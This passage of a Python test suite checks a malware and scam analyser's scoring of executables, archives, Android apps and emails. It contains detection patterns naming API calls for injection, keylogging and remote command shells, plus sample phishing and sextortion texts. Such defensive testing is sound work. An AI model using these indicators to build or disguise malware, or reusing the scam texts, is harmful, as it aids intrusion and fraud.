
        def get_offset_from_rva(self, value):
            return value

    assert programs.hidden_programs(Program(), data) == [("resource 101/101", inner)]
    outer = pe_file()
    monkeypatch.setattr(programs, "hidden_programs", lambda pe, d: [("resource 101", inner)] if d == outer else [])
    f = tmp_path / "a.exe"
    f.write_bytes(outer)
    report = core.analyze(f)
    found = {(x.key, x.location) for x in report.findings}
    assert {("pe.hidden_program", ""), ("pe.remote_commands", "resource 101")} <= found and report.risk == "medium"


def test_table_of_risks_inside(tmp_path, capsys):
    f = tmp_path / "a.zip"
    f.write_bytes(make_zip({"set/x/bad.txt": EICAR, "set/x/ok.txt": "fine", "set/y/invoice.pdf.exe": "x"}))
    report = core.analyze(f)
    ui.show_report(report)
    page = render([report])
    for text in (capsys.readouterr().out, page):
        assert "Risk of the 3 files inside. High: 1, medium: 1, low: 1" in text
        assert "x/bad.txt" in text and "set/x/bad.txt" not in text
    assert report.to_dict()["inner_risks"][0] == {"inside": "set/x/bad.txt", "risk": "high", "score": 10}


def test_emails_have_a_smaller_limit(tmp_path, monkeypatch):
    monkeypatch.setattr(core, "MAX_EMAIL_SIZE", 1000)
    f = tmp_path / "a.eml"
    f.write_text("From: a@example.com\nTo: b@example.com\nSubject: hi\nDate: x\n\n" + "x" * 2000)
    with pytest.raises(i18n.HexHoundError, match=sha256(f.read_bytes()).hexdigest()):
        core.analyze(f)
    f.write_text("fine " * 1000)
    assert core.analyze(f).risk == "low"


GOOD_KEY = "0123456789abcdef" * 3


@pytest.fixture
def no_key(tmp_path, monkeypatch):
    monkeypatch.delenv("ABUSECH_AUTH_KEY", raising=False)
    monkeypatch.setattr(keys, "config_file", lambda: tmp_path / "hexhound" / "config.json")


def bazaar(monkeypatch, answer):
    """A pretend MalwareBazaar. Returns the requests it received."""
    received = []

    def reply(request, timeout):
        received.append(request)
        if isinstance(answer, Exception):
            raise answer
        return io.BytesIO(json.dumps(answer).encode())

    monkeypatch.setattr(detectors.urllib.request, "urlopen", reply)
    return received


def test_key_is_tried_and_saved_for_the_user_only(no_key, monkeypatch, capsys):
    from hexhound.cli import malwarebazaar_key
    received = bazaar(monkeypatch, {"query_status": "hash_not_found"})
    monkeypatch.setattr(keys, "ask", lambda prompt: f"  {GOOD_KEY}\n")
    assert malwarebazaar_key("on") == 0 and keys.load() == GOOD_KEY
    assert received[0].get_header("Auth-key") == GOOD_KEY
    if os.name != "nt":
        assert keys.path().stat().st_mode & 0o777 == 0o600
    assert GOOD_KEY not in "".join(capsys.readouterr())
    assert malwarebazaar_key("off") == 0 and not keys.load()


@pytest.mark.parametrize("typed,answer,saved", [
    ("export ABUSECH_AUTH_KEY", {"query_status": "ok"}, False),
    ("", {"query_status": "ok"}, False),
    (GOOD_KEY, {"query_status": "unknown_auth_key"}, False),
    (GOOD_KEY, urllib.error.HTTPError("", 401, "Unauthorized", {}, None), False),
    (GOOD_KEY, urllib.error.HTTPError("", 500, "Broken", {}, None), False),
    (GOOD_KEY, urllib.error.URLError("no network"), True),
])
def test_wrong_keys_are_not_saved(no_key, monkeypatch, capsys, typed, answer, saved):
    from hexhound.cli import malwarebazaar_key
    bazaar(monkeypatch, answer)
    monkeypatch.setattr(keys, "ask", lambda prompt: typed)
    assert malwarebazaar_key("on") == (0 if saved else 3)
    assert bool(keys.load()) == saved and GOOD_KEY not in "".join(capsys.readouterr())


def test_reputation_answers(no_key, monkeypatch, tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("fine")
    assert "--key on" in core.analyze(f, online=True).runs["reputation"].note
    monkeypatch.setenv("ABUSECH_AUTH_KEY", GOOD_KEY)
    received = bazaar(monkeypatch, {"query_status": "ok", "data": [{"signature": "Example"}]})
    report = core.analyze(f, online=True)
    assert report.risk == "high" and received[0].data == b"query=get_info&hash=" + report.sha256.encode()
    bazaar(monkeypatch, {"query_status": "hash_not_found"})
    report = core.analyze(f, online=True)
    assert report.risk == "low" and not report.incomplete


def eml(sender="Shop <news@shop.example>", subject="News", body="Hello", kind="plain", **headers):
    lines = [f"From: {sender}", "To: me@example.org", f"Subject: {subject}", "Date: Wed, 30 Dec 2026 10:00:00 +0000"]
    lines += [f"{name.replace('_', '-')}: {value}" for name, value in headers.items()]
    return "\n".join(lines + ["MIME-Version: 1.0", f"Content-Type: text/{kind}; charset=utf-8", "", body]).encode()


URGENT = "Your account has been suspended. Verify your account within 24 hours."
FAKE_COIN = "1" + "A" * 30


@pytest.mark.parametrize("risk,key,mail", [
    ("medium", "email.not_verified", eml(Authentication_Results="spf=fail (x) smtp.mailfrom=a.example; dkim=none; dmarc=none; compauth=fail reason=001")),
    ("medium", "email.not_verified", eml(Authentication_Results="mx.example; spf=softfail; dkim=none; dmarc=none")),
    ("low", "email.checks", eml(Authentication_Results="spf=pass (x) smtp.mailfrom=a.example; dkim=pass; dmarc=pass action=none; compauth=pass")),
    ("medium", "email.no_address", eml("Alert <alert@parcel086131>")),
    ("medium", "email.odd_words", eml(subject="Your \u041ficrosoft acc\u043eunt")),
    ("medium", "email.free_sender", eml("Bonus <a@xyz123.onmicrosoft.com>", body="https://other.example/x")),
    ("low", None, eml("App <noreply@app.firebaseapp.com>", body="https://app.firebaseapp.com/verify?x=1")),
    ("medium", "email.filler", eml(body="a1b2" * 40)),
    ("medium", "email.cloud_page", eml(body="https://storage.googleapis.com/bucket/x.html")),
    ("medium", "email.pressure", eml("Support <someone@gmail.com>", body=URGENT)),
    ("low", "email.pressure", eml(body=URGENT)),
    ("low", None, eml(body="Follow us https://bit.ly/x", Authentication_Results="mx.example; dmarc=pass")),
    ("medium", "email.easy_money", eml("Mr X <x@gmail.com>", body="I am a widow. An inheritance of 5 million dollars, you are the beneficiary.")),
    ("medium", "email.blackmail", eml(body=f"I recorded you with your camera on a porn site. Pay bitcoin to {FAKE_COIN}")),
    ("low", None, eml(body="The price of bitcoin rose. My camera is new.")),
    ("low", None, eml(body="http://cgi.shop.example/x/api.dll?ViewItem")),
])
def test_signs_of_scams_in_emails(tmp_path, risk, key, mail):
    f = tmp_path / "a.eml"
    f.write_bytes(mail)
    report = core.analyze(f)
    keys = {x.key: x.severity for x in report.findings}
    assert report.risk == risk and (key is None or key in keys), keys


def test_words_of_scams_do_not_block_the_analysis(tmp_path):
    f = tmp_path / "a.eml"
    for text in ("account " * 40000, "you have " * 40000, "sie haben " * 40000, "a1" * 200000, "usd 1.1" * 50000, "conta a " * 40000):
        f.write_bytes(eml(body=text))
        start = time.monotonic()
        core.analyze(f)
        assert time.monotonic() - start < 5, text[:10]


def test_web_pages_inside_an_app(scan):
    page = make_zip({"index.html": "<p>hi</p>", "app.js": "var a = 1;"})
    risk, keys = scan("a.apk", apk(*permission("INTERNET"), LAUNCHER, files={"assets/page.zip": page}))
    assert risk == "low" and "zip.programs" in keys


@pytest.mark.parametrize("elements,risk", [
    ([LAUNCHER], "medium"),  # an open tool that asks for everything, with its icon in sight
    ([], "high"),  # the same access, hidden from the user
])
def test_apps_that_read_messages_and_notifications(scan, elements, risk):
    asks = permission("INTERNET", "READ_SMS", "SEND_SMS", "REQUEST_INSTALL_PACKAGES")
    listener = ("service", ".Helper", "android.permission.BIND_NOTIFICATION_LISTENER_SERVICE")
    assert scan("a.apk", apk(*asks, listener, *elements))[0] == risk


NET = {"mscoree.dll": ["_CorExeMain"]}


@pytest.mark.parametrize("names,text,risk,key", [
    ("VirtualAllocEx WriteProcessMemory CreateRemoteThread", "", "medium", "pe.injection"),
    ("WriteProcessMemory Wow64SetThreadContext", "", "medium", "pe.hollowing"),
    ("GetAsyncKeyState GetKeyboardState GetForegroundWindow GetWindowTextA", "", "medium", "pe.keylogging"),
    ("capGetDriverDescriptionA TcpClient", "", "medium", "pe.camera"),
    ("RtlSetProcessIsCritical", "", "medium", "pe.critical_process"),
    ("TcpClient Process", "cmd.exe", "medium", "pe.remote_commands"),
    ("TcpClient Process RegistryKey", "", "low", None),
    ("GetAsyncKeyState", "", "low", None),
    ("GetForegroundWindow GetWindowText WebClient", "", "low", None),
    ("GetAsyncKeyState ToUnicodeEx GetForegroundWindow GetWindowTextA capGetDriverDescriptionA TcpClient "
     "NtSetInformationProcess", "", "high", "pe.keylogging"),
])
def test_dotnet_programs(tmp_path, names, text, risk, key):
    f = tmp_path / "a.exe"
    methods = b"\0" + names.replace(" ", "\0").encode() + b"\0" + text.encode("utf-16-le")
    f.write_bytes(pe_file(imports=NET, extra=methods))
    report = core.analyze(f)
    assert report.risk == risk and not report.incomplete, [x.key for x in report.findings]
    assert key is None or key in {x.key for x in report.findings}
